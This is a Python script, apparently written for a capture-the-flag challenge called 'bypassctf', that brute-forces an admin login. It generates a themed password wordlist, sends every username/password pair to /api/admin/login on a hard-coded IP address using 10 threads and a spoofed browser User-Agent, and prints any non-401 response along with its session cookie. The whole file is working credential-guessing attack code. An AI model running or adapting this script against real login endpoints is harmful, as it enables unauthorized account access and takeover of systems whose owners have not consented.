import requests,itertools,sys,time
from concurrent.futures import ThreadPoolExecutor
B="http://20.207.193.56:8800"
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36'
users=["admin","staff","admin@lumora.market","staff@lumora.market","seller@lumora.market","lumora","devjr"]
base=["lumora","admin","staff","seller","ledger","shop","marketplace","market","indian","food","spice","bypass","bypassctf","ctf","devjr","help","support","root","user","owner","internal","bond","store"]
sufs=["","1","12","123","1234","2024","2025","2026","!","@","#","@123","@2026","!@#","#123","-2026","_2026"]
seps=["","-","_","."]
pws=set()
for b in base:
    for s in sufs:
        pws.add(b+s); pws.add(b.capitalize()+s); pws.add(b.upper()+s)
    for b2 in ["admin","staff","seller","2026","123"]:
        for sep in seps:
            pws.add(b+sep+b2); pws.add(b+sep+b2+"!")
            pws.add(b+sep+b2+"2026")
for extra in ["BYPASS_CTF{just_a_decoy_env_keep_digging}","just_a_decoy_env_keep_digging","lumora-ledger-v1","purple-monkey-dishwasher","correct horse battery staple","password1","letmein1"]:
    pws.add(extra)
pws=list(pws)
print("custom pws",len(pws),flush=True)
found=[]
def try_pair(t):
    u,p=t
    try:
        r=requests.post(B+"/api/admin/login",json={"user":u,"pass":p},headers={'User-Agent':UA},timeout=15)
        if r.status_code!=401:
            return (u,p,r.status_code,r.text[:200],r.headers.get('set-cookie'))
    except Exception: return None
pairs=[(u,p) for u in users for p in pws]
t0=time.time()
with ThreadPoolExecutor(max_workers=10) as ex:
    for i,res in enumerate(ex.map(try_pair,pairs)):
        if res:
            print("HIT",res,flush=True); found.append(res); break
        if i and i%1000==0: print("tried",i,"/",len(pairs),"%.0fs"%(time.time()-t0),flush=True)
print("done found",found,"elapsed %.0fs"%(time.time()-t0))
